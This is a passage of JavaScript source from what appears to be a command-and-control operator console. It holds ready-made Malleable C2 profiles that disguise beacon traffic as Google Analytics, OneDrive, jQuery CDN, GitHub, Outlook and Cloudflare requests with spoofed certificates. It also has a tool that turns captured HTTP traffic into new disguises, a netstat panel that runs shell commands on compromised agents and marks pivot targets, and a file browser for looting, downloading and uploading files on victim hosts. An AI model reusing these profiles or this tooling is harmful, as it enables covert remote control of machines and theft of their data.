        header "Content-Type" "application/json; charset=utf-8";

        id {
            base64url;
            parameter "channel";
        }

        output {
            mask;
            base64;
            print;
        }
    }

    server {
        header "Content-Type" "application/json; charset=utf-8";

        output {
            mask;
            base64;
            prepend "{\\"ok\\":true,\\"ts\\":\\"";
            append "\\"}";
            print;
        }
    }
}
`},
{name:"Google APIs",icon:"search",desc:"Blends with Google Analytics and Fonts API traffic. Uses measurement protocol URIs.",tags:[["cdn","t-cdn"],["api","t-api"]],source:`# Google Analytics / APIs Profile
set sleeptime "50000";
set jitter    "25";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36";
set host_stage "false";

https-certificate {
    set CN   "www.google-analytics.com";
    set O    "Google LLC";
    set C    "US";
    set validity "365";
}

http-get {
    set uri "/collect /g/collect /analytics.js";

    client {
        header "Accept" "*/*";
        header "Accept-Encoding" "gzip, deflate, br";
        header "Referer" "https://www.google.com/";

        parameter "v" "2";
        parameter "tid" "G-AB12CD34EF";
        parameter "cid" "1234567890.9876543210";

        metadata {
            base64url;
            parameter "_p";
        }
    }

    server {
        header "Content-Type" "image/gif";
        header "Cache-Control" "no-cache, no-store, must-revalidate";
        header "X-Content-Type-Options" "nosniff";

        output {
            mask;
            base64;
            print;
        }
    }
}

http-post {
    set uri "/batch /j/collect";

    client {
        header "Content-Type" "application/x-www-form-urlencoded";

        id {
            netbios;
            parameter "gtm";
        }

        output {
            mask;
            base64url;
            print;
        }
    }

    server {
        header "Content-Type" "text/plain";
        header "Access-Control-Allow-Origin" "*";

        output {
            mask;
            base64;
            print;
        }
    }
}
`},
{name:"OneDrive Sync",icon:"cloud",desc:"Mimics Microsoft OneDrive file sync and delta API patterns with Azure certificate.",tags:[["saas","t-saas"],["cdn","t-cdn"]],source:`# Microsoft OneDrive Sync Profile
set sleeptime "55000";
set jitter    "30";
set useragent "Microsoft SkyDriveSync 24.125.0623.0001 ship; Windows NT 10.0 (22631)";
set host_stage "false";

https-certificate {
    set CN   "onedrive.live.com";
    set O    "Microsoft Corporation";
    set C    "US";
    set validity "365";
}

http-get {
    set uri "/v1.0/me/drive/root/delta /v1.0/me/drive/recent /v1.0/me/drive/sharedWithMe";

    client {
        header "Accept" "application/json";
        header "X-RequestStats" "SDK-Version=Graph-dotnet-2.0";

        metadata {
            base64url;
            prepend "Bearer ";
            header "Authorization";
        }
    }

    server {
        header "Content-Type" "application/json; odata.metadata=minimal";
        header "request-id" "c9a7b3e1-f2d4-4a6c-8e0b-1d3f5a7c9e2b";
        header "x-ms-ags-diagnostic" "{\\"ServerInfo\\":{\\"DataCenter\\":\\"West Europe\\"}}";

        output {
            mask;
            base64;
            prepend "{\\"@odata.context\\":\\"https://graph.microsoft.com/v1.0/$metadata#Collection(driveItem)\\",\\"value\\":[{\\"name\\":\\"";
            append "\\"}]}";
            print;
        }
    }
}

http-post {
    set uri "/v1.0/me/drive/items/upload /v1.0/me/drive/root/children";

    client {
        header "Content-Type" "application/json";
        header "X-ClientCorrelationId" "4e7f2a1b-3d8c-9e0f-6b5a";

        id {
            base64url;
            header "X-RequestId";
        }

        output {
            mask;
            base64;
            print;
        }
    }

    server {
        header "Content-Type" "application/json";

        output {
            mask;
            base64;
            prepend "{\\"id\\":\\"";
            append "\\",\\"status\\":\\"uploaded\\"}";
            print;
        }
    }
}
`},
{name:"jQuery CDN",icon:"code",desc:"Classic CDN evasion profile disguised as jQuery and static asset requests. Widely used baseline.",tags:[["cdn","t-cdn"],["web","t-web"]],source:`# jQuery / Static Asset CDN Profile
set sleeptime "60000";
set jitter    "20";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36";
set host_stage "false";

http-get {
    set uri "/jquery-3.7.1.min.js /jquery-3.7.1.slim.min.js /jquery.min.map";

    client {
        header "Accept" "*/*";
        header "Accept-Encoding" "gzip, deflate";
        header "Referer" "https://code.jquery.com/";

        metadata {
            base64url;
            prepend "__cfduid=";
            header "Cookie";
        }
    }

    server {
        header "Content-Type" "application/javascript; charset=utf-8";
        header "Cache-Control" "public, max-age=31536000";
        header "X-Content-Type-Options" "nosniff";
        header "Access-Control-Allow-Origin" "*";

        output {
            mask;
            base64;
            prepend "/*! jQuery v3.7.1 | (c) OpenJS Foundation | jquery.org/license */\\n!function(e,t){\\"use strict\\";";
            append "\\n}(window);";
            print;
        }
    }
}

http-post {
    set uri "/npm/jquery@3.7.1 /ajax/libs/jquery/3.7.1/jquery.min.js";

    client {
        header "Content-Type" "application/octet-stream";
        header "Origin" "https://cdnjs.cloudflare.com";

        id {
            base64url;
            parameter "v";
        }

        output {
            mask;
            base64;
            print;
        }
    }

    server {
        header "Content-Type" "application/javascript";

        output {
            mask;
            base64;
            print;
        }
    }
}
`},
{name:"GitHub API",icon:"git",desc:"Disguises traffic as GitHub REST API calls for repository and gist operations.",tags:[["api","t-api"],["saas","t-saas"]],source:`# GitHub REST API Profile
set sleeptime "40000";
set jitter    "30";
set useragent "GitHub-Hookshot/v1";
set host_stage "false";

https-certificate {
    set CN   "api.github.com";
    set O    "GitHub, Inc.";
    set C    "US";
    set validity "365";
}

http-get {
    set uri "/repos/notifications /gists /user/repos";

    client {
        header "Accept" "application/vnd.github+json";
        header "X-GitHub-Api-Version" "2022-11-28";

        metadata {
            base64url;
            prepend "ghp_";
            header "Authorization";
        }
    }

    server {
        header "Content-Type" "application/json; charset=utf-8";
        header "X-RateLimit-Limit" "5000";
        header "X-RateLimit-Remaining" "4987";
        header "X-GitHub-Request-Id" "E4A2:1C3B:5F6D:7E8A:9B0C";

        output {
            mask;
            base64;
            prepend "[{\\"id\\":";
            append ",\\"node_id\\":\\"MDQ6R2lzdA\\"}]";
            print;
        }
    }
}

http-post {
    set uri "/gists /repos/issues/comments";

    client {
        header "Content-Type" "application/json";
        header "Accept" "application/vnd.github+json";

        id {
            base64url;
            header "X-GitHub-Delivery";
        }

        output {
            mask;
            base64;
            print;
        }
    }

    server {
        header "Content-Type" "application/json; charset=utf-8";

        output {
            mask;
            base64;
            prepend "{\\"id\\":\\"";
            append "\\",\\"created_at\\":\\"2025-01-01T00:00:00Z\\"}";
            print;
        }
    }
}
`},
{name:"Outlook / O365",icon:"mail",desc:"Emulates Microsoft Outlook Web and Exchange Online REST API traffic with OAuth tokens.",tags:[["saas","t-saas"],["api","t-api"]],source:`# Microsoft Outlook / Office 365 Profile
set sleeptime "35000";
set jitter    "25";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36 Edg/125.0.0.0";
set host_stage "false";

https-certificate {
    set CN   "outlook.office365.com";
    set O    "Microsoft Corporation";
    set C    "US";
    set validity "365";
}

http-get {
    set uri "/owa/service.svc /api/v2.0/me/mailfolders/inbox/messages /api/v2.0/me/calendarview";

    client {
        header "Accept" "application/json; odata.metadata=minimal";
        header "X-OWA-CANARY" "sK9aL3mN7pQ2rT5u";
        header "X-AnchorMailbox" "user@contoso.com";

        metadata {
            base64url;
            prepend "Bearer eyJ0eXAi";
            header "Authorization";
        }
    }

    server {
        header "Content-Type" "application/json; odata.metadata=minimal; odata.streaming=true";
        header "X-CalculatedBETarget" "DM6PR12MB4567.namprd12.prod.outlook.com";
        header "X-MS-Diagnostics" "1;FRA;EXCH";

        output {
            mask;
            base64;
            prepend "{\\"@odata.context\\":\\"https://outlook.office365.com/api/v2.0/$metadata#Me/Messages\\",\\"value\\":[{\\"Id\\":\\"";
            append "\\"}]}";
            print;
        }
    }
}

http-post {
    set uri "/owa/service.svc?action=SendMessage /api/v2.0/me/sendmail";

    client {
        header "Content-Type" "application/json; charset=utf-8";
        header "X-OWA-ActionId" "9f2e1d3c-4b5a-6c7d-8e9f";

        id {
            base64url;
            header "X-OWA-CorrelationId";
        }

        output {
            mask;
            base64;
            print;
        }
    }

    server {
        header "Content-Type" "application/json";

        output {
            mask;
            base64;
            print;
        }
    }
}
`},
{name:"Cloudflare Workers",icon:"bolt",desc:"Blends with Cloudflare Workers edge compute and KV storage API traffic patterns.",tags:[["cdn","t-cdn"],["api","t-api"]],source:`# Cloudflare Workers Edge Profile
set sleeptime "40000";
set jitter    "30";
set useragent "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/125.0.0.0 Safari/537.36";
set host_stage "false";

https-certificate {
    set CN   "workers.dev";
    set O    "Cloudflare, Inc.";
    set C    "US";
    set validity "365";
}

http-get {
    set uri "/cdn-cgi/trace /cdn-cgi/rum /api/kv/values";

    client {
        header "Accept" "application/json, text/plain, */*";
        header "Accept-Encoding" "gzip, deflate, br";
        header "CF-Connecting-IP" "203.0.113.42";

        metadata {
            base64url;
            prepend "cf_clearance=";
            header "Cookie";
        }
    }

    server {
        header "Content-Type" "application/json";
        header "CF-RAY" "8a2b3c4d5e6f7g8h-FRA";
        header "CF-Cache-Status" "DYNAMIC";
        header "Server" "cloudflare";

        output {
            mask;
            base64;
            prepend "{\\"success\\":true,\\"result\\":\\"";
            append "\\",\\"errors\\":[]}";
            print;
        }
    }
}

http-post {
    set uri "/api/kv/write /api/worker/invoke";

    client {
        header "Content-Type" "application/json";
        header "CF-Worker" "production";

        id {
            base64url;
            header "X-Request-Id";
        }

        output {
            mask;
            base64;
            print;
        }
    }

    server {
        header "Content-Type" "application/json";
        header "CF-RAY" "8a2b3c4d5e6f7g8h-FRA";

        output {
            mask;
            base64;
            prepend "{\\"success\\":true,\\"result\\":\\"";
            append "\\"}";
            print;
        }
    }
}
`}
];

function showC2Library(){
  const ol = document.createElement("div");
  ol.className = "c2pe-lib-overlay";
  ol.onclick = e => { if(e.target===ol) ol.remove(); };
  let cards = C2PE_LIBRARY.map((p,i) =>
    `<div class="c2pe-lib-card" data-idx="${i}" data-name="${esc(p.name.toLowerCase())}" onclick="c2peLoadLib(${i})">
       <h4><span class="lib-icon">${ico(p.icon)}</span> ${esc(p.name)}</h4>
       <p>${esc(p.desc)}</p>
       <div class="c2pe-lib-tags">${p.tags.map(t => `<span class="c2pe-lib-tag ${t[1]}">${t[0]}</span>`).join("")}</div>
     </div>`
  ).join("");
  ol.innerHTML = `<div class="c2pe-lib-panel">
    <button class="c2pe-lib-close" title="Close" onclick="this.closest('.c2pe-lib-overlay').remove()">${ico('close')}</button>
    <div class="c2pe-lib-hdr">
      <h3>${ico('books')} Profile Library</h3>
      <input type="text" placeholder="Search profiles..." oninput="c2peLibFilter(this.value)">
    </div>
    <div class="c2pe-lib-grid" id="c2pe-lib-grid">${cards}</div>
  </div>`;
  document.body.appendChild(ol);
}

function c2peLibFilter(q){
  q = q.toLowerCase();
  document.querySelectorAll(".c2pe-lib-card").forEach(c => {
    c.style.display = c.dataset.name.includes(q) ? "" : "none";
  });
}

function c2peLoadLib(idx){
  const p = C2PE_LIBRARY[idx];
  if(!p) return;
  const ta = document.getElementById("c2pe-textarea");
  if(!ta) return;
  ta.value = p.source;
  _c2ProfileSource = p.source;
  ta.dispatchEvent(new Event("input"));
  document.querySelector(".c2pe-lib-overlay")?.remove();
  toast("ok","C2 Profile","Loaded: "+p.name,3000);
}

function showBurpImport(){
  const overlay = document.createElement("div");
  overlay.className = "burp-overlay";
  overlay.onclick = e => { if(e.target===overlay) overlay.remove(); };
  overlay.innerHTML = `
<div class="burp-panel">
  <button class="loot-close" title="Close" onclick="this.closest('.burp-overlay').remove()">${ico('close')}</button>
  <h3>${ico('search')} Import from Burp Suite</h3>
  <p style="font-size:11px;color:var(--text2);margin:0 0 12px">Paste a raw HTTP request and its response from Burp Suite, ZAP, or any proxy. A Malleable C2 profile will be generated that mimics this traffic pattern.</p>

  <div class="burp-row">
    <div class="burp-col">
      <label>HTTP Request (raw)</label>
      <textarea id="burp-req" placeholder="GET /api/v2/telemetry HTTP/1.1\nHost: analytics.example.com\nAccept: application/json\nCookie: session=abc123\n\n"></textarea>
    </div>
    <div class="burp-col">
      <label>HTTP Response (raw, optional)</label>
      <textarea id="burp-res" placeholder="HTTP/1.1 200 OK\nContent-Type: application/json\nCache-Control: no-cache\n\n{&quot;status&quot;:&quot;ok&quot;,&quot;data&quot;:[]}"></textarea>
    </div>
  </div>

  <div class="burp-section">Beacon Data Placement</div>
  <div class="burp-opts">
    <div>
      <label>Metadata (http-get)</label>
      <select id="burp-meta-loc">
        <option value="header" selected>Header</option>
        <option value="parameter">URL Parameter</option>
        <option value="body">Body (POST only)</option>
      </select>
      <input id="burp-meta-name" value="Cookie" placeholder="Header/param name" style="margin-top:4px">
    </div>
    <div>
      <label>Beacon ID (http-post)</label>
      <select id="burp-id-loc">
        <option value="parameter" selected>URL Parameter</option>
        <option value="header">Header</option>
        <option value="body">Body</option>
      </select>
      <input id="burp-id-name" value="sid" placeholder="Header/param name" style="margin-top:4px">
    </div>
    <div>
      <label>Encoding</label>
      <select id="burp-enc">
        <option value="base64url" selected>base64url</option>
        <option value="base64">base64</option>
        <option value="netbios">netbios</option>
        <option value="netbiosu">netbiosu</option>
      </select>
    </div>
  </div>

  <div class="burp-actions">
    <button onclick="this.closest('.burp-overlay').remove()">Cancel</button>
    <button class="burp-generate" onclick="burpGenerate()">${ico('bolt')} Generate Profile</button>
  </div>
</div>`;
  document.body.appendChild(overlay);
}

async function burpGenerate(){
  const req = document.getElementById("burp-req")?.value || "";
  const res = document.getElementById("burp-res")?.value || "";
  if(!req.trim()){ toast("warn","Burp Import","Paste a raw HTTP request",3000); return; }
  const enc = document.getElementById("burp-enc")?.value || "base64url";
  try{
    const data = await api("/api/server/c2-profile/from-burp", {
      method:"POST",
      body:JSON.stringify({
        request: req,
        response: res,
        metadata_location: document.getElementById("burp-meta-loc")?.value || "header",
        metadata_name: document.getElementById("burp-meta-name")?.value || "Cookie",
        metadata_encoding: enc,
        id_location: document.getElementById("burp-id-loc")?.value || "parameter",
        id_name: document.getElementById("burp-id-name")?.value || "sid",
        id_encoding: enc,
        output_encoding: enc,
      })
    });
    if(data.error){ toast("err","Burp Import",data.error,4000); return; }
    const ta = document.getElementById("c2pe-textarea");
    if(ta){
      ta.value = data.profile;
      _c2ProfileSource = data.profile;
      ta.dispatchEvent(new Event("input"));
    }
    document.querySelector(".burp-overlay")?.remove();
    toast("ok","Burp Import",`Profile generated from ${data.method} ${data.uri} (${data.headers_count} headers, ${data.params_count} params)`,5000);
  }catch(e){
    toast("err","Burp Import","Failed: "+e.message,4000);
  }
}

// ── Netstat view ──
const NET_SERVICES = {
  21:"FTP",22:"SSH",23:"Telnet",25:"SMTP",53:"DNS",67:"DHCP",68:"DHCP",
  80:"HTTP",110:"POP3",111:"RPC",135:"MSRPC",137:"NetBIOS",138:"NetBIOS",
  139:"SMB",143:"IMAP",161:"SNMP",389:"LDAP",443:"HTTPS",445:"SMB",
  465:"SMTPS",514:"Syslog",515:"LPD",587:"SMTP",631:"CUPS",636:"LDAPS",
  993:"IMAPS",995:"POP3S",1080:"SOCKS",1433:"MSSQL",1521:"Oracle",
  2049:"NFS",3306:"MySQL",3389:"RDP",5432:"Postgres",5900:"VNC",
  5985:"WinRM",5986:"WinRM-S",6379:"Redis",8080:"HTTP-Alt",8443:"HTTPS-Alt",
  8888:"HTTP-Alt",9200:"Elastic",9300:"Elastic",27017:"MongoDB",
};
const NET_SUSPICIOUS = new Set([
  4444,5555,1234,31337,9999,6666,6667,6697,7777,8000,
  4443,2222,1337,13337,43,50050,
]);
const NET_INTEREST = {
  22:"highlight",23:"warn",135:"warn",139:"warn",445:"warn",
  3389:"highlight",5900:"highlight",5985:"highlight",5986:"highlight",
  1433:"highlight",3306:"highlight",5432:"highlight",6379:"highlight",
  389:"highlight",636:"highlight",
};

function parseNetstat(raw){
  const rows = [];
  const lines = raw.split("\n");
  for(const line of lines){
    const trimmed = line.trim();
    if(!trimmed || /^(Active|Proto|----)/.test(trimmed)) continue;
    // Linux: tcp 0 0 0.0.0.0:22 0.0.0.0:* LISTEN 1234/sshd
    let m = trimmed.match(/^(tcp6?|udp6?)\s+\d+\s+\d+\s+(\S+)\s+(\S+)\s+(\S+)(?:\s+(\S+))?/);
    if(m){
      rows.push({proto:m[1],local:m[2],remote:m[3],state:m[4],proc:m[5]||""});
      continue;
    }
    // Windows: TCP 0.0.0.0:445 0.0.0.0:0 LISTENING
    m = trimmed.match(/^(TCP|UDP)\s+(\S+)\s+(\S+)\s+(\S+)/i);
    if(m){
      rows.push({proto:m[1].toLowerCase(),local:m[2],remote:m[3],state:m[4],proc:""});
    }
  }
  return rows;
}

function extractPort(addr){
  if(!addr) return null;
  const i = addr.lastIndexOf(":");
  if(i<0) return null;
  const p = parseInt(addr.substring(i+1),10);
  return isNaN(p)?null:p;
}

function assessConn(row){
  const lport = extractPort(row.local);
  const rport = extractPort(row.remote);
  const tags = [];
  if(lport && NET_SERVICES[lport]) tags.push({text:NET_SERVICES[lport],cls:"svc"});
  if(rport && NET_SERVICES[rport]) tags.push({text:NET_SERVICES[rport],cls:"svc"});
  if(lport && NET_SUSPICIOUS.has(lport)) tags.push({text:ico("warn")+" suspicious port",cls:"warn"});
  if(rport && NET_SUSPICIOUS.has(rport)) tags.push({text:ico("warn")+" suspicious port",cls:"warn"});
  const interest = (lport && NET_INTEREST[lport]) || (rport && NET_INTEREST[rport]);
  if(interest) tags.push({text: interest==="warn"?"attack surface":"pivot target",cls:interest});
  if(row.state && /ESTABLISHED/i.test(row.state)){
    const r = row.remote.replace(/:\d+$/,"");
    if(r && r!=="0.0.0.0" && r!=="*" && r!=="::" && !r.startsWith("127."))
      tags.push({text:"active",cls:"active"});
  }
  if(/LISTEN/i.test(row.state)) tags.push({text:"listening",cls:"listen"});
  return tags;
}

async function showNetstat(){
  if(!selectedAgent) return;
  const cmd = 'netstat -tlnp 2>/dev/null || netstat -an';
  await api("/api/agents/"+selectedAgent+"/task",{
    method:"POST", body:JSON.stringify({cmd:"shell", args:cmd, data:""})
  });
  openPanel("Network", '<div class="t-pending">Waiting for agent...</div>');
  if(panelPollTimer) clearInterval(panelPollTimer);
  panelPollTimer = setInterval(() => pollNetstatResult(cmd), 1500);
  pollHistory(selectedAgent);
}

async function pollNetstatResult(cmd){
  if(!selectedAgent) return;
  const hist = await api("/api/agents/"+selectedAgent+"/history");
  const matches = hist.filter(h => h.cmd==="shell" && h.args===cmd);
  const last = matches[matches.length-1];
  if(!last || last.status==="pending" || last.status===null) return;
  if(panelPollTimer){ clearInterval(panelPollTimer); panelPollTimer=null; }
  const body = document.getElementById("panel-body");
  if(!body) return;
  if(last.status!=="ok"){ body.innerHTML='<div class="t-error">'+esc(last.output||"(error)")+'</div>'; return; }
  const rows = parseNetstat(last.output||"");
  if(!rows.length){ body.innerHTML='<div class="t-output">'+esc(last.output||"(no output)")+'</div>'; return; }

  const listen = rows.filter(r => /LISTEN/i.test(r.state));
  const established = rows.filter(r => /ESTABLISH/i.test(r.state));
  const other = rows.filter(r => !/LISTEN|ESTABLISH/i.test(r.state));
  const warnCount = rows.filter(r => {
    const lp = extractPort(r.local), rp = extractPort(r.remote);
    return (lp && NET_SUSPICIOUS.has(lp)) || (rp && NET_SUSPICIOUS.has(rp));
  }).length;

  let html = '<div class="ns-summary">'
    +'<div class="ns-stat"><span class="ns-num">'+rows.length+'</span><span class="ns-lbl">Total</span></div>'
    +'<div class="ns-stat listen"><span class="ns-num">'+listen.length+'</span><span class="ns-lbl">Listening</span></div>'
    +'<div class="ns-stat active"><span class="ns-num">'+established.length+'</span><span class="ns-lbl">Established</span></div>';
  if(warnCount) html += '<div class="ns-stat warn"><span class="ns-num">'+warnCount+'</span><span class="ns-lbl">'+ico("warn")+' Suspicious</span></div>';
  html += '</div>';

  function renderSection(title, items){
    if(!items.length) return "";
    let s = '<div class="ns-section"><div class="ns-title">'+title+' ('+items.length+')</div>';
    s += '<table class="ns-table"><thead><tr><th>Proto</th><th>Local</th><th>Remote</th><th>State</th><th>Process</th><th>Assessment</th></tr></thead><tbody>';
    for(const r of items){
      const tags = assessConn(r);
      const hasWarn = tags.some(t => t.cls==="warn");
      s += '<tr class="'+(hasWarn?"ns-row-warn":"")+'"><td>'+esc(r.proto)+'</td>'
        +'<td class="ns-addr">'+esc(r.local)+'</td>'
        +'<td class="ns-addr">'+esc(r.remote)+'</td>'
        +'<td>'+esc(r.state)+'</td>'
        +'<td>'+esc(r.proc)+'</td>'
        +'<td>'+tags.map(t=>'<span class="ns-tag '+t.cls+'">'+t.text+'</span>').join("")+'</td></tr>';
    }
    s += '</tbody></table></div>';
    return s;
  }

  html += renderSection("Listening", listen);
  html += renderSection("Established", established);
  html += renderSection("Other", other);
  body.innerHTML = html;
}

// ── File browser ──
let fbPath = "/";
let fbVisible = false;
let fbData = [];
let fbTreeDirs = {};
let fbSelected = null;

const FB_ICONS = {
  directory:"folder", code:"code", text:"doc", image:"image", archive:"archive",
  binary:"cpu", cert:"cert", database:"database", file:"doc"
};

/** The sprite name for a file type a beacon reported, or the plain-file
 *  one. An own-property read: `FB_ICONS[type]` walks Object.prototype, so
 *  a reported type of "constructor" or "toString" answered with a
 *  function whose source then went on to be interpolated into markup. */
function fbIconFor(type){
  return Object.prototype.hasOwnProperty.call(FB_ICONS, type)
    ? FB_ICONS[type] : FB_ICONS.file;
}

function fbFormatSize(bytes){
  if(bytes < 1024) return bytes + " B";
  if(bytes < 1048576) return (bytes/1024).toFixed(1) + " KB";
  if(bytes < 1073741824) return (bytes/1048576).toFixed(1) + " MB";
  return (bytes/1073741824).toFixed(2) + " GB";
}

function openFileBrowser(path){
  if(!selectedAgent) return;
  if(!path && fbVisible){ closePanel(); return; }
  fbPath = path || "/";
  fbVisible = true;
  fbSelected = null;

  openPanel("File Browser", `
    <div class="filebrowser">
      <div class="fb-tree" id="fb-tree"></div>
      <div class="fb-main">
        <div class="fb-path">
          <button title="Up one directory" onclick="openFileBrowser(parentDir(fbPath))">${ico('arrow-up')}</button>
          <span style="flex:1;overflow:hidden;text-overflow:ellipsis;white-space:nowrap">` + esc(fbPath) + `</span>
          <button title="Reload this directory" onclick="openFileBrowser(fbPath)">${ico('refresh')}</button>
        </div>
        <div class="fb-upload-zone" id="fb-drop" onclick="fbUploadClick()"
             ondragover="event.preventDefault();this.classList.add('drag-over')"
             ondragleave="this.classList.remove('drag-over')"
             ondrop="event.preventDefault();this.classList.remove('drag-over');fbDropUpload(event.dataTransfer.files)">
          ${ico('upload')} Drop files or click to upload
        </div>
        <div class="fb-list" id="fb-list"><div class="t-pending">Loading...</div></div>
        <div class="fb-detail" id="fb-detail" style="display:none"></div>
      </div>
    </div>`);

  fbLoadDir(fbPath);
}

async function fbLoadDir(path){
  fbPath = path;
  fbSelected = null;
  const detail = document.getElementById("fb-detail");
  if(detail) detail.style.display = "none";
  const pathEl = document.querySelector(".fb-path span");
  if(pathEl) pathEl.textContent = fbPath;
  const list = document.getElementById("fb-list");
  if(list) list.innerHTML = '<div class="t-pending">Loading...</div>';

  await api("/api/agents/"+selectedAgent+"/task",{
    method:"POST", body:JSON.stringify({cmd:"lsjson", args:path, data:""})
  });
  pollHistory(selectedAgent);
  setTimeout(fbPollResult, 1500);
}

async function fbPollResult(){
  if(!fbVisible || !selectedAgent) return;
  const hist = await api("/api/agents/"+selectedAgent+"/history");
  const matches = hist.filter(h => h.cmd==="lsjson" && h.args===fbPath);
  const last = matches[matches.length-1];
  if(!last || last.status==="pending" || last.status===null){
    setTimeout(fbPollResult, 1000);
    return;
  }
  if(last.status==="ok" && last.output){
    let parsed;
    try{ parsed = JSON.parse(last.output); }catch(e){ parsed = null; }
    if(parsed && parsed.entries){
      fbData = parsed.entries;
      fbRenderList();
      fbUpdateTree();
      return;
    }
  }
  const list = document.getElementById("fb-list");
  if(list) list.innerHTML = '<div class="t-system">Could not read directory</div>';
}

function fbRenderList(){
  const list = document.getElementById("fb-list");
  if(!list) return;
  list.innerHTML = "";
  const dirs = fbData.filter(e => e.is_dir).sort((a,b) => a.name.localeCompare(b.name));
  const files = fbData.filter(e => !e.is_dir).sort((a,b) => a.name.localeCompare(b.name));
  [...dirs, ...files].forEach(f => {
    const entry = document.createElement("div");
    const isDir = f.is_dir;
    entry.className = "fb-entry " + (isDir ? "dir" : "file");
    if(fbSelected && fbSelected.name === f.name) entry.classList.add("selected");
    const fullPath = fbPath.endsWith("/") ? fbPath+f.name : fbPath+"/"+f.name;
    const iconName = fbIconFor(f.type);
    const sizeStr = isDir ? "" : fbFormatSize(f.size||0);
    const mtime = (f.mtime||"").substring(0,16);
    const ftype = f.type || "";

    let html = ico(iconName)
      +'<span class="name">'+esc(f.name)+(f.is_link?" → "+esc(f.link_target||""):"")+'</span>';
    if(ftype && !isDir) html += '<span class="ftype '+esc(ftype)+'">'+esc(ftype)+'</span>';
    html += '<span class="size">'+esc(sizeStr)+'</span>'
      +'<span class="mtime">'+esc(mtime)+'</span>';
    // No name in an attribute. A directory entry's name comes from the
    // target's file system, and an `onclick` is a JavaScript string inside
    // an HTML attribute: the HTML parser decodes `&#39;` before the
    // JavaScript parser sees it, so `esc` could not help here and the
    // backslash the old code added was itself never escaped. The path
    // rides in `data-fb-path`, where it is only ever text, and
    // `fbBindActions` below attaches the handler.
    html += '<span class="actions">';
    if(isDir){
      html += '<button title="Loot (zip)" data-fb-act="loot" data-fb-path="'+esc(fullPath)+'">'+ico("gem")+'</button>';
    } else {
      html += '<button title="Download" data-fb-act="download" data-fb-path="'+esc(fullPath)+'">'+ico("download")+'</button>'
        +'<button title="View" data-fb-act="cat" data-fb-path="'+esc(fullPath)+'">'+ico("eye")+'</button>';
    }
    html += '</span>';
    html += '<span class="perm">'+esc(f.mode||"")+'</span>';
    entry.innerHTML = html;
    fbBindActions(entry);

    entry.onclick = e => {
      if(e.target.closest(".actions")) return;
      if(isDir && !e.ctrlKey){ fbLoadDir(fullPath); return; }
      fbSelected = f;
      fbShowDetail(f, fullPath);
      list.querySelectorAll(".fb-entry").forEach(el => el.classList.remove("selected"));
      entry.classList.add("selected");
    };
    list.appendChild(entry);
  });
  if(!fbData.length) list.innerHTML = '<div class="t-system">Empty directory</div>';
}

function fbShowDetail(f, fullPath){
  const detail = document.getElementById("fb-detail");
  if(!detail) return;
  detail.style.display = "block";
  const iconName = fbIconFor(f.type);
  let html = '<div class="fd-header"><span class="fd-ico">'+ico(iconName)+'</span>'
    +'<span class="fd-name">'+esc(f.name)+'</span></div>'
    +'<div class="fd-grid">';
  html += '<span class="fd-lbl">Path</span><span class="fd-val">'+esc(fullPath)+'</span>';
  html += '<span class="fd-lbl">Type</span><span class="fd-val highlight">'+esc(f.type||"file")+'</span>';
  html += '<span class="fd-lbl">Size</span><span class="fd-val">'+esc(fbFormatSize(f.size||0))+' ('+esc(String(f.size||0))+' bytes)</span>';
  html += '<span class="fd-lbl">Mode</span><span class="fd-val" style="font-family:var(--mono)">'+esc(f.mode||"?")+'</span>';
  if(f.owner) html += '<span class="fd-lbl">Owner</span><span class="fd-val">'+esc(f.owner)+(f.group?":"+esc(f.group):"")+'</span>';
  html += '<span class="fd-lbl">Modified</span><span class="fd-val">'+esc(f.mtime||"?")+'</span>';
  html += '<span class="fd-lbl">Accessed</span><span class="fd-val">'+esc(f.atime||"?")+'</span>';
  html += '<span class="fd-lbl">Created</span><span class="fd-val">'+esc(f.ctime||"?")+'</span>';
  if(f.is_link) html += '<span class="fd-lbl">Link</span><span class="fd-val warn">→ '+esc(f.link_target||"?")+'</span>';
  if(f.type==="cert") html += '<span class="fd-lbl">'+ico("warn")+'</span><span class="fd-val warn">Certificate / Key file</span>';
  html += '</div>';
  const ep = esc(fullPath);
  html += '<div class="fd-actions">';
  if(f.is_dir){
    html += '<button class="fd-btn loot" data-fb-act="loot" data-fb-path="'+ep+'">'+ico("gem")+' Loot (zip)</button>';
    html += '<button class="fd-btn" data-fb-act="open" data-fb-path="'+ep+'">'+ico("folder-open")+' Open</button>';
  } else {
    html += '<button class="fd-btn dl" data-fb-act="download" data-fb-path="'+ep+'">'+ico("download")+' Download</button>';
    html += '<button class="fd-btn" data-fb-act="cat" data-fb-path="'+ep+'">'+ico("eye")+' View</button>';
  }
  html += '<button class="fd-btn up" data-fb-act="upload" data-fb-path="'+ep+'">'+ico("upload")+' Upload here</button>';
  html += '</div>';
  detail.innerHTML = html;
  fbBindActions(detail);
}

// One handler per container, attached after the markup is in the DOM, and
// the only place that turns a `data-fb-act` into a call. The path is read
// with `dataset`, which hands back the text the attribute holds and never
// parses it -- which is the whole point of the change: there is no
// context in which a file name is code.
const FB_ACTIONS = {
  loot: path => fbLootDir(path),
  open: path => fbLoadDir(path),
  download: path => fbDownloadFile(path),
  upload: path => fbUploadTo(path),
  cat: path => {
    const input = document.getElementById("cmd-input");
    if(!input) return;
    input.value = "cat " + path;
    input.focus();
  },
};

function fbBindActions(root){
  if(!root) return;
  root.querySelectorAll("[data-fb-act]").forEach(el => {
    el.onclick = ev => {
      // The entry row has its own click handler for selection; the
      // buttons used to stop propagation inline.
      ev.stopPropagation();
      const act = FB_ACTIONS[el.dataset.fbAct];
      if(act) act(el.dataset.fbPath || "");
    };
  });
}

function fbDownloadFile(path){
  if(!selectedAgent) return;
  const inp = document.getElementById("cmd-input");
  inp.value = "download " + path;
  sendCmd();
}

function fbLootDir(path){
  if(!selectedAgent) return;
  const inp = document.getElementById("cmd-input");
  inp.value = "loot " + path;
  sendCmd();
}

function fbUploadTo(path){
  if(!selectedAgent) return;
  const input = document.createElement("input");
  input.type = "file";
  input.onchange = async () => {
    const file = input.files[0];
    if(!file) return;
    const reader = new FileReader();
    reader.onload = () => {
